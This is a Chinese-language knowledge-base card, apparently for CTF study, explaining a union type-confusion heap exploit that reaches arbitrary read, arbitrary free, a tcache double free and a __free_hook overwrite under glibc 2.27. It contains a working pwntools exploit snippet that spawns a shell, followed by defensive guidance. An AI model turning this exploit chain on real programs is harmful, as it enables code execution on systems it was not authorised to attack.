---
id: binary-pwn-heap-union-type-confusion-arb-read-free-tcache-freehook
title: union 类型混淆把 long 当指针：任意地址读 + 任意地址 free，双份堆地址制造 tcache double free 覆写 __free_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: union-type-confusion-arb-read-free-tcache-freehook
tags:
- pwn
- union
- type-confusion
- arbitrary-read
- arbitrary-free
- tcache
- double-free
- free-hook
- glibc
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1206
  verified_at: '2026-12-14T02:39:24+08:00'
  notes: 已对照原文与4张截图核对：long/str 类型混淆任意读、fpool 匹配任意 free、双索引同堆地址 double free、tcache 投毒覆写 __free_hook 的链与图04内存布局一致；glibc 2.27 为原文复现环境。
url: /docs/binary/pwn/heap/binary-pwn-heap-union-type-confusion-arb-read-free-tcache-freehook/
draft: false
kb_aliases:
- union 类型混淆任意读
- long/str 共享内存类型混淆
- 任意地址 free
- fpool 重复释放
- 伪链表 double free
---

## 一句话结论

菜单程序用 `union { char *p_char; long d_long; double d_double; }` 存放列表元素，写入与读取的类型都由用户选择：用 long 写入一个地址、再用 str 读取，就得到任意地址读（`%s` 解引用）；del 时按 `fpool[i] == data.p_char` 匹配后 `free(data.p_char)` 且不清空 fpool，配合 long 写入的任意地址得到任意地址 free；把同一堆块地址写进两个索引再依次删除即构成 double free，最终 tcache 投毒覆写 `__free_hook` 为 `system` 拿 shell。

## 原理

- **union 共享内存 + 用户选择解释类型**：`Data` 的 `p_char`/`d_long`/`d_double` 共享同一 8 字节。`get` 按用户选择的类型用 `%ld`/`%lf`/`%s` 输出同一块内存：以 long 写入 `addr` 后以 str 读取，程序把 `addr` 当 `char *` 解引用输出，即任意地址读。
- **伪链表 del 的释放逻辑**：`del` 先在 fpool（strdup 返回指针的登记表）里线性查找 `fpool[i] == data.p_char`，命中则 `free(data.p_char)`。由于 `p_char` 可被 edit(long) 写成任意值，free 目标完全可控 → 任意地址 free；且 free 后 fpool 条目不清空，同一地址可被再次匹配释放 → 可重复 free。
- **双份堆地址制造 double free**：edit 用 long 把两个索引的 union 都写成同一个已分配堆块地址，再连续删除这两个索引，同一 chunk 被 free 两次；glibc 2.27 的 tcache 不检查重复释放，chunk 在 tcache 链上形成自环。
- **tcache 投毒**：double free 后连续三次 strdup 分配命中同一 chunk：第一次分配把 `__free_hook` 地址作为字符串写入 chunk 数据区（覆写 fd），第二次分配把 `/bin/sh` 写入该 chunk，第三次分配返回 `__free_hook` 并写入 `system`。之后释放内容为 `/bin/sh` 的 chunk，触发 `__free_hook(system)` 拿 shell。
- **泄露前提**：无 PIE 时 GOT/BSS 地址固定：把 `puts@got` 写进 union 用 str 读出 libc 地址；把 fpool/全局 list 地址写进 union 读出堆指针。

## 触发条件

- 程序把多种类型放进 union，且读写类型由用户输入决定（或类型记录与解释不一致），没有在读写两侧强制一致；
- 释放逻辑依赖"指针等于登记表条目"来判定，而该指针可由另一类型写入任意值，且释放后不清理登记；
- glibc 2.27 等 tcache 无 double free 检测的版本（或相应检测可绕过）；
- 需要泄露 libc/堆地址（无 PIE 或存在其他泄露原语）。

## 利用步骤

1. 用 str 类型 add 两个元素（如 `/bin/sh`），占据索引 0、1。
2. 泄露 libc：edit(0, long, puts@got)；get(0, str) 读出 puts 地址，减去 libc 符号偏移得基址。
3. 泄露堆：edit(0, long, &fpool 或全局 list 地址)；get(0, str) 读出堆指针，减去已知偏移得堆基址。
4. 恢复两索引为同一堆块地址：edit(0, long, chunk_addr)、edit(1, long, chunk_addr)。
5. 依次 del(1)、del(0)：同一 chunk 两次进入 tcache（double free）。
6. tcache 投毒：add(str, p64(__free_hook))；add(str, "/bin/sh")；add(str, p64(system))。
7. del 索引 0（内容 `/bin/sh` 的 chunk）触发 `__free_hook` 调用 `system("/bin/sh")`。

## PoC

原文 exp 核心片段（pwntools）：

```python
puts_got = elf.got["puts"]
Edit(0, "long", str(puts_got))
Show(0, "str")
libc_base = u64(p.recvline().strip(b'\n').ljust(8, b'\x00')) - libc.sym['puts']

bss_lis = 0x602100
Edit(0, "long", str(bss_lis))
Show(0, "str")
heap_base = u64(p.recvline().strip(b'\n').ljust(8, b'\x00')) - 0x2b0

Edit(0, "long", str(heap_base + 0x2b0))
Edit(1, "long", str(heap_base + 0x2b0))
Delete(1)
Delete(0)
Add("str", p64(libc_base + libc.sym['__free_hook']))
Add("str", "/bin/sh\x00")
Add("str", p64(libc_base + libc.sym['system']))
Delete(0)
p.interactive()
```

调试时在 double free 后可见 tcache 链上两个相同的 chunk 指针、fpool 中登记同一地址。无独立二进制，PoC 为原文 exp 的机制归纳。

## 变体与关联

- 变体一：union 中 double 与指针混淆同理（`%lf` 与 `%s` 互换解释）。
- 变体二：若释放登记表换成"按指针匹配后删除"，同样可用任意指针值触发任意 free；未清空登记即可重复释放。
- 关联：本卡入口是 union 类型混淆，落地是标准 tcache double free → `__free_hook` 链，可与 `binary-pwn-heap-*` 下 tcache 投毒卡互相参照；与"函数指针与状态指针共享内存"型 union 缺陷（同一文章的另一手法）区别在于本卡利用的是数据指针的解释歧义而非函数指针覆盖。

## 检测与防御

- 读写两侧强制类型一致：union 元素记录类型标签，读/写前校验标签与实际存储类型；
- 释放接口不要按"指针等于登记条目"匹配后 free，改为按索引释放并在释放后清空登记（置 NULL/移出表）；
- 升级 glibc 获得 tcache double free 检测（tcache key）与 safe-linking；
- 编译期启用 PIE，降低 GOT/BSS 固定地址泄露的便利性；对 `__free_hook` 等敏感符号使用 glibc 2.34+（已移除 hook）。
